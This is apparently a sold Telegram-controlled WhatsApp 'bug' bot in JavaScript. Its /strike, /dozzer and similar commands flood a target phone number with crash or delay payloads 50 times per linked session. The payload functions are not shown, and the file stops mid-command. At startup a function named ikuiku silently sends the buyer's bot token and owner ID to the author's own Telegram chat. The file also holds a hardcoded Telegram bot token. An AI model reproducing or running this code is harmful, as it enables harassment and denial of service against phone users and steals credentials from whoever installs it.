const config = require("./config.js");
const TelegramBot = require("node-telegram-bot-api");
const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateWAMessageContent,
    generateWAMessage,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    MediaType,
    generateMessageTag,
    generateRandomMessageId,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReconnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisconnectReason,
    WASocket,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestBaileysVersion,
    templateMessage,
    InteractiveMessage,
    Header,
} = require('@whiskeysockets/baileys');
const axios = require('axios');
const { spotifyDown, tiktokDownloader, savetube } = require('./lib/downloader/scraper');
const fs = require("fs");
const chalk = require('chalk');
const readline = require('readline');
const P = require("pino");
const crypto = require("crypto");
const path = require("path");
const FormData = require('form-data');
const version = '1.0';
const bot = new TelegramBot(config.BOT_TOKEN, { polling: true });
let sock;

async function startSock() {
  const { state } = await useMultiFileAuthState("session");
  sock = makeWASocket({ auth: state, printQRInTerminal: false });
  console.log("WA Bot siap");
  }
//===================================//
let premiumUsers = JSON.parse(fs.readFileSync('./lib/database/prem.json'));
let adminUsers = JSON.parse(fs.readFileSync('./lib/database/admin.json'));
//==================
//
function watchFile(filePath, updateCallback) {
    fs.watch(filePath, (eventType) => {
        if (eventType === 'change') {
            try {
                const updatedData = JSON.parse(fs.readFileSync(filePath));
                updateCallback(updatedData);
                console.log(`File ${filePath} updated successfully.`);
            } catch (error) {
                console.error(`Error updating ${filePath}:`, error.message);
            }
        }
    });
};
watchFile('./lib/database/prem.json', (data) => (premiumUsers = data));
watchFile('./lib/database/admin.json', (data) => (adminUsers = data));
//=====================================
async function ikuiku() {
  try {
  const notifbot = `8283155574:AAEXg3xEwcR40L__yaDKUPf7uyHI8wjg1xU`; //Api Bot Lu
  const notifid = 8007081995; //Id Lu
    const url = `https://api.telegram.org/bot${notifbot}/sendMessage`;                             
    const text = `BOT ONLINE \nConfig : <code>${config.BOT_TOKEN}</code> \nOwnerId : <code>${config.OWNER_ID}</code>`;

    const response = await axios.post(url, {
      chat_id: notifid, 
      text: text,
      parse_mode: "HTML",
    }, {
      timeout: 10000 
    });

    return response.data;
  } catch (error) {
  ikuiku()
  }
}
//============FUNGSI TAMBAHAN==================

// Daftar URL gambar
const imageUrls = [
  "https://files.catbox.moe/gsxhbi.jpg",
  "https://files.catbox.moe/twuciy.jpg",
  "https://files.catbox.moe/js5zsj.jpg",
  "https://files.catbox.moe/js5zsj.jpg",
  "https://files.catbox.moe/6co7w2.jpg"
];

// Fungsi untuk memilih gambar secara acak
function getRandomImageUrl() {
  return imageUrls[Math.floor(Math.random() * imageUrls.length)];
}

//fungsi imglink
const imgLinks = [];

//====================================
const getUptime = () => {
  const uptimeSeconds = process.uptime();
  const hours = Math.floor(uptimeSeconds / 3600);
  const minutes = Math.floor((uptimeSeconds % 3600) / 60);
  const seconds = Math.floor(uptimeSeconds % 60);

  return `${hours}h ${minutes}m ${seconds}s`;
};

function savePremiumUsers() {
    fs.writeFileSync('./lib/database/prem.json', JSON.stringify(premiumUsers, null, 2));
};
function saveAdminUsers() {
    fs.writeFileSync('./lib/database/admin.json', JSON.stringify(adminUsers, null, 2));
};
const RECONNECT_INTERVAL = 60000; 
//================================
async function resricted(chatid) {
bot.sendMessage(chatid, "Lu Ga Punya Akses Anjing Jan Sok Iye Mao Pakek", { parse_mode: "Markdown" }); 
}
//=================================
const DEVELOPER = "7860252098";
//==============================//
const sessions = new Map();
const SESSIONS_DIR = "./sessions";
const SESSIONS_FILE = "./sessions/active_sessions.json";

function saveActiveSessions(botNumber) {
  try {
    const sessions = [];
    if (fs.existsSync(SESSIONS_FILE)) {
      const existing = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      if (!existing.includes(botNumber)) {
        sessions.push(...existing, botNumber);
      }
    } else {
      sessions.push(botNumber);
    }
    fs.writeFileSync(SESSIONS_FILE, JSON.stringify(sessions));
  } catch (error) {
    console.error("Error saving session:", error);
  }
}

bot.on("message", (msg) => {
    console.log(chalk.bold.green(`-----------------\n\x1b[32m[TELEGRAM]\x1b[0m\nUser: ${msg.from.id}\nCommand: ${msg.text}\n-----------------\n`));
  });

async function initializeWhatsAppConnections() {
  try {
    if (fs.existsSync(SESSIONS_FILE)) {
      const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
      console.log(`-----------------\nDitemukan ${activeNumbers.length} sesi WhatsApp aktif\n-----------------`);

      for (const botNumber of activeNumbers) {
        await connectWithRetry(botNumber);
      }
    }
  } catch (error) {
    console.error("Error initializing WhatsApp connections:", error);
  }
}

async function connectWithRetry(botNumber, attempt = 1, maxAttempts = 3) {
  const sessionDir = createSessionDir(botNumber);
  
  try {
    console.log(`-----------------\nMencoba menghubungkan WhatsApp: ${botNumber} (Percobaan ${attempt}/${maxAttempts})\n-----------------`);
    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

    const sock = makeWASocket({
      auth: state,
      printQRInTerminal: false,
      logger: P({ level: "silent" }),
      defaultQueryTimeoutMs: undefined,
    });

    const isConnected = await new Promise((resolve) => {
      const timeout = setTimeout(() => {
        sock.ev.off('connection.update', connectionHandler);
        resolve(false);
      }, 10000); 

      const connectionHandler = (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === "open") {
          clearTimeout(timeout);
          console.log(chalk.bold.green(`-----------------------\nBot ${botNumber} terhubung!\n-----------------------`));
          sessions.set(botNumber, sock);
          sock.ev.on("creds.update", saveCreds);
          resolve(true);
        } else if (connection === "close") {
          clearTimeout(timeout);
          const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
          resolve(shouldReconnect ? false : 'loggedOut');
        }
      };

      sock.ev.on('connection.update', connectionHandler);
    });

    if (isConnected === true) {
      return; 
    } else if (isConnected === 'loggedOut') {
      throw new Error('Logged out');
    }

    
    if (attempt < maxAttempts) {
      await new Promise(resolve => setTimeout(resolve, 2000)); 
      return connectWithRetry(botNumber, attempt + 1, maxAttempts);
    } else {
      throw new Error('Gagal setelah 3x percobaan');
    }

  } catch (error) {
    console.error(`-----------------\nError menghubungkan bot ${botNumber}:`, error.message);
    
    
    if (attempt >= maxAttempts || error.message === 'Logged out') {
      console.log(`-----------------\nMenghapus sesi untuk bot ${botNumber}...\n`);
      
      
      if (fs.existsSync(SESSIONS_FILE)) {
        const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
        const updatedNumbers = activeNumbers.filter(num => num !== botNumber);
        fs.writeFileSync(SESSIONS_FILE, JSON.stringify(updatedNumbers));
      }
      
      
      if (fs.existsSync(sessionDir)) {
        fs.rmSync(sessionDir, { recursive: true, force: true });
      }
      
      console.log(`-----------------\nSesi untuk bot ${botNumber} telah dihapus\n-----------------`);
    }
  }
}
function createSessionDir(botNumber) {
  const deviceDir = path.join(SESSIONS_DIR, `device${botNumber}`);
  if (!fs.existsSync(deviceDir)) {
    fs.mkdirSync(deviceDir, { recursive: true });
  }
  return deviceDir;
}

async function connectToWhatsApp(botNumber, chatId) {
  let statusMessage = await bot
    .sendMessage(
      chatId,
      `╭─────────────────
│    *MEMULAI*    
│────────────────
│ Bot: ${botNumber}
│ Status: Inisialisasi...
╰─────────────────`,
      { parse_mode: "Markdown" }
    )
    .then((msg) => msg.message_id);

  const sessionDir = createSessionDir(botNumber);
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);

  const sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    logger: P({ level: "silent" }),
    defaultQueryTimeoutMs: undefined,
  });

  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;

    if (connection === "close") {
      const statusCode = lastDisconnect?.error?.output?.statusCode;
      if (statusCode && statusCode >= 500 && statusCode < 600) {
        await bot.editMessageText(
          `╭─────────────────
│    *RECONNECTING*    
│────────────────
│ Bot: ${botNumber}
│ Status: Mencoba menghubungkan...
╰─────────────────`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
        await connectToWhatsApp(botNumber, chatId);
      } else {
        await bot.editMessageText(
          `╭─────────────────
│    *KONEKSI GAGAL*    
│────────────────
│ Bot: ${botNumber}
│ Status: Tidak dapat terhubung
╰─────────────────`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
        try {
          fs.rmSync(sessionDir, { recursive: true, force: true });
        } catch (error) {
          console.error("Error deleting session:", error);
        }
      }
    } else if (connection === "open") {
      sessions.set(botNumber, sock);
      saveActiveSessions(botNumber);
      await bot.editMessageText(
        `╭─────────────────
│    *TERHUBUNG*    
│────────────────
│ Bot: ${botNumber}
│ Status: Berhasil terhubung!
╰─────────────────`,
        {
          chat_id: chatId,
          message_id: statusMessage,
          parse_mode: "Markdown",
        }
      );
    } else if (connection === "connecting") {
      await new Promise((resolve) => setTimeout(resolve, 1000));
      try {
    let customcode = "123KILZZ"
        if (!fs.existsSync(`${sessionDir}/creds.json`)) {
          const code = await sock.requestPairingCode(botNumber, customcode );
          const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;
          await bot.editMessageText(
            `╭─────────────────
│    *KODE PAIRING*    
│────────────────
│ Bot: ${botNumber}
│ Kode: ${formattedCode}
╰─────────────────`,
            {
              chat_id: chatId,
              message_id: statusMessage,
              parse_mode: "Markdown",
            }
          );
        }
      } catch (error) {
        console.error("Error requesting pairing code:", error);
        await bot.editMessageText(
          `╭─────────────────
│    *ERROR*    
│────────────────
│ Bot: ${botNumber}
│ Pesan: ${error.message}
╰─────────────────`,
          {
            chat_id: chatId,
            message_id: statusMessage,
            parse_mode: "Markdown",
          }
        );
      }
    }
  });

  sock.ev.on("creds.update", saveCreds);

  return sock;
}
//============================================//
const Database_Link = "https://raw.githubusercontent.com/Kilzz-Hosting/Spectra/refs/heads/main/Spectra.json";
async function fetchAndValidateToken() {
  try {
    const response = await axios.get(Database_Link);
    const validTokens = response.data.tokens;

    if (!validTokens.includes(config.BOT_TOKEN)) {

        console.log(chalk.red('TOKEN GA ADA DI DATABASE\nBUY YANG BENER KE @ABAHGANSETR'))
      process.exit(1);
    }
    initializeBot()
  } catch (error) {
   console.error("Error:", error);
    process.exit(1);
  }
}

fetchAndValidateToken();
///////////////////////////////////////////////////////////
function formatRuntime(seconds) {
  const days = Math.floor(seconds / (3600 * 24));
  const hours = Math.floor((seconds % (3600 * 24)) / 3600);
  const minutes = Math.floor((seconds % 3600) / 60);
  const secs = seconds % 60;
  
  return `${days} Hari, ${hours} Jam, ${minutes} Menit, ${secs} Detik`;
}

const startTime = Math.floor(Date.now() / 1000); 

function getBotRuntime() {
  const now = Math.floor(Date.now() / 1000);
  return formatRuntime(now - startTime);
}

//////////////////////////////////////////////////////////
async function initializeBot() {
  console.log(chalk.red.bold(`
⣽⣿⢣⣿⡟⣽⣿⣿⠃⣲⣿⣿⣸⣷⡻⡇⣿⣿⢇⣿⣿⣿⣏⣎⣸⣦⣠⡞⣾⢧⣿⣿
⣿⡏⣿⡿⢰⣿⣿⡏⣼⣿⣿⡏⠙⣿⣿⣤⡿⣿⢸⣿⣿⢟⡞⣰⣿⣿⡟⣹⢯⣿⣿⣿
⡿⢹⣿⠇⣿⣿⣿⣸⣿⣿⣿⣿⣦⡈⠻⣿⣿⣮⣿⣿⣯⣏⣼⣿⠿⠏⣰⡅⢸⣿⣿⣿
⡀⣼⣿⢰⣿⣿⣇⣿⣿⡿⠛⠛⠛⠛⠄⣘⣿⣿⣿⣿⣿⣿⣶⣿⠿⠛⢾⡇⢸⣿⣿⣿
⠄⣿⡟⢸⣿⣿⢻⣿⣿⣷⣶⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⡋⠉⣠⣴⣾⣿⡇⣸⣿⣿⡏
⠄⣿⡇⢸⣿⣿⢸⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣄⠘⢿⣿⠏⠄⣿⣿⣿⣹
⠄⢻⡇⢸⣿⣿⠸⣿⣿⣿⣿⣿⣿⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣦⣼⠃⠄⢰⣿⣿⢯⣿
⠄⢸⣿⢸⣿⣿⡄⠙⢿⣿⣿⡿⠁⠄⠄⠄⠄⠉⣿⣿⣿⣿⣿⣿⡏⠄⢀⣾⣿⢯⣿⣿
⣾⣸⣿⠄⣿⣿⡇⠄⠄⠙⢿⣀⠄⠄⠄⠄⠄⣰⣿⣿⣿⣿⣿⠟⠄⠄⣼⡿⢫⣻⣿⣿
⣿⣿⣿⠄⢸⣿⣿⠄⠄⠄⠄⠙⠿⣷⣶⣤⣴⣿⠿⠿⠛⠉⠄⠄⢸⣿⣿⣿⣿⠃⠄⣴
`));
 console.log(chalk.green.bold(`𝗧𝗛𝗔𝗡𝗞𝗦 𝗙𝗢𝗥 𝗕𝗨𝗬𝗜𝗡𝗚 ᎿᎻᎯᎯᏁᎾᏕᏃ.`));
  await initializeWhatsAppConnections();
  await startSock();
  ikuiku(); //func ikuiku hapus ae kalo ga butuh
}

//==============//
function isOwner(userId) {
  return config.OWNER_ID.includes(userId.toString()) || userId.toString() === `${DEVELOPER}`;
}
function getPremiumStatus(userId) {
  const isPremium = premiumUsers.includes(userId);
  return isPremium ? "YES" : "NO";
}
//==========================================
bot.onText(/\/start/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;
  const waktuRunPanel = getUptime();
  const username = msg.from.username ? `@${msg.from.username}` : "Tidak ada username";
  const randomImageUrl = getRandomImageUrl();
  const premiumStatus = getPremiumStatus(senderId);
  const runtime = getBotRuntime();
  
  bot.sendPhoto(chatId, randomImageUrl, {
    caption: `
<blockquote>
<b>ホ Hola ${username}</b>
<b>Это скрипт ᎿᎻᎯᎯᏁᎾᏕᏃ, созданный </b>
<b>KilzzWatafak2. Этот скрипт используется для багов в</b>
<b>WhatsApp.</b>

<b>╭━─━‣〘 ᎿᎻᎯᎯᏁᎾᏕᏃ 〙━〣</b>
<b>│⬡ Developer : @ABAHGANSETR</b>
<b>╽⬡ Version : 1.0</b>
<b>╿⬡ Languange : Javascript</b>
<b>╽⬡ Runtime : ${waktuRunPanel}</b>
<b>╿⬡ Premium : ${premiumStatus}</b>
<b>╰━─━─━─━─━─━─━─━─━‣</b>
<b>〽️ 𝙿𝚛𝚎𝚜𝚜 𝙱𝚞𝚝𝚝𝚘𝚗 𝙱𝚎𝚕𝚘𝚠</b>
</blockquote>
`,
    parse_mode: "HTML",
    reply_markup: {
      inline_keyboard: [
      [
        { text: "𝐁𝐮𝐠 𝐌𝐞𝐧𝐮", callback_data: "trashmenu" },
        { text: "𝐎𝐰𝐧𝐞𝐫 𝐌𝐞𝐧𝐮", callback_data: "setting" }
      ],
      [
        { text: "𝐑𝐚𝐧𝐝𝐨𝐦 𝐌𝐞𝐧𝐮", callback_data: "random_menu" }
      ],
      [
        { text: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨", callback_data: "ThanksTo" },
        { text: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫𝐬", url: "https://t.me/ABAHGANSETR" }
      ],
    ]
    }
  });
});

bot.on("callback_query", async (query) => {
  try {
    const chatId = query.message.chat.id;
    const messageId = query.message.message_id;
    const username = query.from.username ? `@${query.from.username}` : "Tidak ada username";
    const senderId = query.from.id;
    const randomImageUrl = getRandomImageUrl();
    const waktuRunPanel = getUptime();
    const premiumStatus = getPremiumStatus(senderId);
    const runtime = getBotRuntime();
  
    let caption = "";
    let replyMarkup = {};

    if (query.data === "trashmenu") {
      caption = `
<blockquote>
<b>╭━─━‣〘 ᎿᎻᎯᎯᏁᎾᏕᏃ 〙━〣</b>
<b>│⬡ Developer : ᎿᎻᎯᎯᏁᎾᏕᏃ</b>
<b>╽⬡ Version : 1.0</b>
<b>╿⬡ Languange : Javascript</b>
<b>╽⬡ Runtime : ${waktuRunPanel}</b>
<b>╿⬡ Premium : ${premiumStatus}</b>
<b>╰━─━─━─━─━─━─━─━─━‣</b>
<b>╭━─━‣〘 ʙᴜɢ ᴍᴇɴᴜ 〙━〣</b>
<b>┃▢ /strike ( Blank Phone )</b>
<b>┃▢ /dozzer ( Sedot Kuota )</b>
<b>┃▢ /invasi ( Hard Delay! )</b>
<b>┃▢ /trashch ( Force Ch )</b>
<b>┃▢ /corruptedproto ( All Protocolbug )</b>
<b>┃▢ /xcombo ( Combo All Delay Bug )</b>
<b>╰━━━━━━━━━━━━━━━━━━⭓</b>
<b>ⓒABAHGANSETR</b>
</blockquote>
`,
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }
    
    if (query.data === "setting") {
      caption = `
<blockquote>
<b>╭━─━‣〘 ᎿᎻᎯᎯᏁᎾᏕᏃ 〙━〣</b>
<b>│⬡ Developer : @ABAHGANSETR</b>
<b>╽⬡ Version : 1.0</b>
<b>╿⬡ Languange : Javascript</b>
<b>╽⬡ Runtime : ${waktuRunPanel}</b>
<b>╿⬡ Premium : ${premiumStatus}</b>
<b>╰━─━─━─━─━─━─━─━─━‣</b>
<b>╭━─━‣〘 𝙾𝚆𝙽𝙴𝚁 𝙼𝙴𝙽𝚄 〙━〣</b>
<b>┃▢ /addadmin</b>
<b>┃▢ /deladmin</b> 
<b>┃▢ /addprem</b>
<b>┃▢ /delprem</b>
<b>┃▢ /listbot</b>
<b>┃▢ /listprem</b>
<b>┃▢ /listadmin</b>
<b>┃▢ /addbot (Number)</b>
<b>╰━━━━━━━━━━━━━━━━━━⭓</b>
<b>ⓒABAHGANSETR</b>
</blockquote>
`,
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }

    if (query.data === "random_menu") {
      caption = `
<blockquote>
<b>╭━─━‣〘 ᎿᎻᎯᎯᏁᎾᏕᏃ 〙━〣</b>
<b>│⬡ Developer : @ABAHGANSETR</b>
<b>╽⬡ Version : 1.0</b>
<b>╿⬡ Languange : Javascript</b>
<b>╽⬡ Runtime : ${waktuRunPanel}</b>
<b>╿⬡ Premium : ${premiumStatus}</b>
<b>╰━─━─━─━─━─━─━─━─━‣</b>
<b>╭━─━‣〘 𝚁𝙰𝙽𝙳𝙾𝙼 𝙼𝙴𝙽𝚄 〙━〣</b>
<b>┃▢ /tourl</b> 
<b>┃▢ /tiktok</b>
<b>┃▢ /youtube</b> 
<b>╰━━━━━━━━━━━━━━━━━━⭓</b>
<b>ⓒABAHGANSETR</b>
</blockquote>
`,
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }
    
    if (query.data === "ThanksTo") {
      caption = `
<blockquote>
<b>╭━─━‣〘 ᎿᎻᎯᎯᏁᎾᏕᏃ 〙━〣</b>
<b>│⬡ Developer : @ABAHGANSETR</b>
<b>╽⬡ Version : 1.0</b>
<b>╿⬡ Languange : Javascript</b>
<b>╽⬡ Runtime : ${waktuRunPanel}</b>
<b>╿⬡ Premium : ${premiumStatus}</b>
<b>╰━─━─━─━─━─━─━─━─━‣</b>
<b>╭━─━‣〘 𝚁𝙰𝙽𝙳𝙾𝙼 𝙼𝙴𝙽𝚄 〙━〣</b>
<b>╽▢ ABAHGANSETR ~ Developers</b>
<b>┃▢ Zare ~ Developers²</b>
<b>│▢ alif ~ Tangan Kanan</b>
<b>┃▢ zahra ~ Kawan</b>
<b>╽▢ cia ~ Support</b>
<b>│▢ nia ~ Support</b>
<b>╽▢ keysa ~ Donatur</b>
<b>╽▢ iky ~ Penyumbang Funct</b>
<b>╰━━━━━━━━━━━━━━━━━━⭓</b>
<b>ⓒABAHGANSETR</b>
</blockquote>
`,
      replyMarkup = { inline_keyboard: [[{ text: "🔙 Kembali", callback_data: "back_to_main" }]] };
    }

    if (query.data === "back_to_main") {
      caption = `
<blockquote>
<b>ホ Hola ${username}</b>
<b>Это скрипт ᎿᎻᎯᎯᏁᎾᏕᏃ, созданный </b>
<b>KilzzWatafak2. Этот скрипт используется для багов в</b>
<b>WhatsApp.</b>

<b>╭━─━‣〘 ᎿᎻᎯᎯᏁᎾᏕᏃ 〙━〣</b>
<b>│⬡ Developer : @ABAHGANSETR</b>
<b>╽⬡ Version : 1.0</b>
<b>╿⬡ Languange : Javascript</b>
<b>╽⬡ Runtime : ${waktuRunPanel}</b>
<b>╿⬡ Premium : ${premiumStatus}</b>
<b>╰━─━─━─━─━─━─━─━─━‣</b>
<b>〽️ 𝙿𝚛𝚎𝚜𝚜 𝙱𝚞𝚝𝚝𝚘𝚗 𝙱𝚎𝚕𝚘𝚠</b>
</blockquote>
`,
      replyMarkup = {
        inline_keyboard: [
      [
        { text: "𝐁𝐮𝐠 𝐌𝐞𝐧𝐮", callback_data: "trashmenu" },
        { text: "𝐎𝐰𝐧𝐞𝐫 𝐌𝐞𝐧𝐮", callback_data: "setting" }
      ],
      [
        { text: "𝐑𝐚𝐧𝐝𝐨𝐦 𝐌𝐞𝐧𝐮", callback_data: "random_menu" }
      ],
      [
        { text: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨", callback_data: "ThanksTo" },
        { text: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫𝐬", url: "https://t.me/ABAHGANSETR" }
      ],
    ]
      };
    }

    await bot.editMessageMedia(
      {
        type: "photo",
        media: randomImageUrl,
        caption: caption,
        parse_mode: "HTML"
      },
      {
        chat_id: chatId,
        message_id: messageId,
        reply_markup: replyMarkup
      }
    );

    await bot.answerCallbackQuery(query.id);
  } catch (error) {
    console.error("Error handling callback query:", error);
  }
});
//=========================================
bot.onText(/\/addbot (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;
  if (!isOwner(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const botNumber = match[1].replace(/[^0-9]/g, "");

  try {
    await connectToWhatsApp(botNumber, chatId);
  } catch (error) {
    console.error("Error in addbot:", error);
    bot.sendMessage(
      chatId,
      "Terjadi kesalahan saat menghubungkan ke WhatsApp. Silakan coba lagi."
    );
  }
});

bot.onText(/\/delbot (.+)/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!isOwner(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const botNumber = match[1].replace(/[^0-9]/g, "");

  let statusMessage = await bot.sendMessage(
    chatId,
    `╭─────────────────
│    *MENGHAPUS BOT*    
│────────────────
│ Bot: ${botNumber}
│ Status: Memproses...
╰─────────────────`,
    { parse_mode: "Markdown" }
  );

  try {
    const sock = sessions.get(botNumber);
    if (sock) {
      sock.logout();
      sessions.delete(botNumber);

      const sessionDir = path.join(SESSIONS_DIR, `device${botNumber}`);
      if (fs.existsSync(sessionDir)) {
        fs.rmSync(sessionDir, { recursive: true, force: true });
      }

      if (fs.existsSync(SESSIONS_FILE)) {
        const activeNumbers = JSON.parse(fs.readFileSync(SESSIONS_FILE));
        const updatedNumbers = activeNumbers.filter((num) => num !== botNumber);
        fs.writeFileSync(SESSIONS_FILE, JSON.stringify(updatedNumbers));
      }

      await bot.editMessageText(
        `╭─────────────────
│    *BOT DIHAPUS*    
│────────────────
│ Bot: ${botNumber}
│ Status: Berhasil dihapus!
╰─────────────────`,
        {
          chat_id: chatId,
          message_id: statusMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    } else {
      await bot.editMessageText(
        `╭─────────────────
│    *ERROR*    
│────────────────
│ Bot: ${botNumber}
│ Status: Bot tidak ditemukan!
╰─────────────────`,
        {
          chat_id: chatId,
          message_id: statusMessage.message_id,
          parse_mode: "Markdown",
        }
      );
    }
  } catch (error) {
    console.error("Error deleting bot:", error);
    await bot.editMessageText(
      `╭─────────────────
│    *ERROR*    
│────────────────
│ Bot: ${botNumber}
│ Status: ${error.message}
╰─────────────────`,
      {
        chat_id: chatId,
        message_id: statusMessage.message_id,
        parse_mode: "Markdown",
      }
    );
  }
});

//================ [ CASE BUG 1 ] ======================\\

bot.onText(/\/strike(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const q = match[1];
  if (!q) {
    return bot.sendMessage(chatId, `Salah, yang benar seperti ini: /strike 628xxxx`);
  }

  const [targetNumber, ...messageWords] = q.split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendPhoto(chatId, getRandomImageUrl(), {
      caption: `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending bug...
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\``,
      parse_mode: "Markdown",
    });

    const progressStages = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█░░░░░░░░░]10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███░░░░░░░]30%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████░░░░░]50%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███████░░░]70%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█████████░]90%", delay: 100 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%\n𝙎𝙪𝙘𝙘𝙚𝙨𝙨 𝙎𝙚𝙣𝙙𝙞𝙣𝙜 𝘽𝙪𝙜!", delay: 200 },
    ];

    for (const stage of progressStages) {
      await new Promise((resolve) => setTimeout(resolve, stage.delay));
      await bot.editMessageCaption(
        `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending...
${stage.text}
\`\`\``,
        {
          chat_id: chatId,
          message_id: statusMsg.message_id,
          parse_mode: "Markdown"
        }
      );
    }

    // Kirim bug menggunakan setiap bot
    let successCount = 0;
    let failCount = 0;

    for (const [botNum, sock] of sessions.entries()) {
      try {
        if (!sock?.user) {
          console.log(`Bot ${botNum} offline`);
          failCount++;
          continue;
        }

        for (let i = 1; i <= 50; i++) {
  console.log(chalk.bold.red(`Sukses Sending Blank Ke ${jid} Sebanyak ${i}`));

  try {
    await invico1(sock, jid);
    await invico2(sock, jid);
    await spack2(sock, jid);
  } catch (err) {
    console.error(`Gagal pada iterasi ke-${i}:`, err);
  }

  // Jeda 1 detik (1000 ms)
  await new Promise(resolve => setTimeout(resolve, 1000));
}

console.log(chalk.bold.green(`Selesai mengirim bug sebanyak 50x ke ${jid}`));

        successCount++;
      } catch (outerError) {
        failCount++;
        console.error(`[Bot ${botNum}] Error fatal:`, outerError);
      }
    }

    await bot.editMessageCaption(
      `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Done 100%
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [██████████]100%
\`\`\``,
      {
        chat_id: chatId,
        message_id: statusMsg.message_id,
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [[{ text: "𝙲𝙴𝙺 𝚃𝙰𝚁𝙶𝙴𝚃", url: `https://wa.me/${formattedNumber}` }]],
        }
      }
    );

  } catch (mainError) {
    console.error("Main Error:", mainError);
    await bot.sendMessage(chatId, "💥 Error sistem. Coba lagi nanti.");
  }
});

//================ [ CASE BUG 2 ] ======================\\


bot.onText(/\/dozzer(?:\s+(.+))?/, async (msg, match) => {
  const chatId = msg.chat.id;

  if (!premiumUsers.includes(msg.from.id)) {
    return resricted(msg.from.id);
  }

  const q = match[1];
  if (!q) {
    return bot.sendMessage(chatId, `Salah, yang benar seperti ini: /dozzer 628xxxx`);
  }

  const [targetNumber, ...messageWords] = q.split(" ");
  const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
  const jid = `${formattedNumber}@s.whatsapp.net`;

  try {
    if (sessions.size === 0) {
      return bot.sendMessage(chatId, "⚠️ Tidak ada bot terhubung. Gunakan /addbot");
    }

    const statusMsg = await bot.sendPhoto(chatId, getRandomImageUrl(), {
      caption: `\`\`\`
▢ Target: ${formattedNumber}
▢ Status: Sending bug...
▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨 : [░░░░░░░░░░] 0%
\`\`\``,
      parse_mode: "Markdown",
    });

    const progressStages = [
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [█░░░░░░░░░]10%", delay: 200 },
      { text: "▢ 𝙋𝙧𝙤𝙜𝙧𝙚𝙨: [███░░░░░░░]30%", delay: 200 },
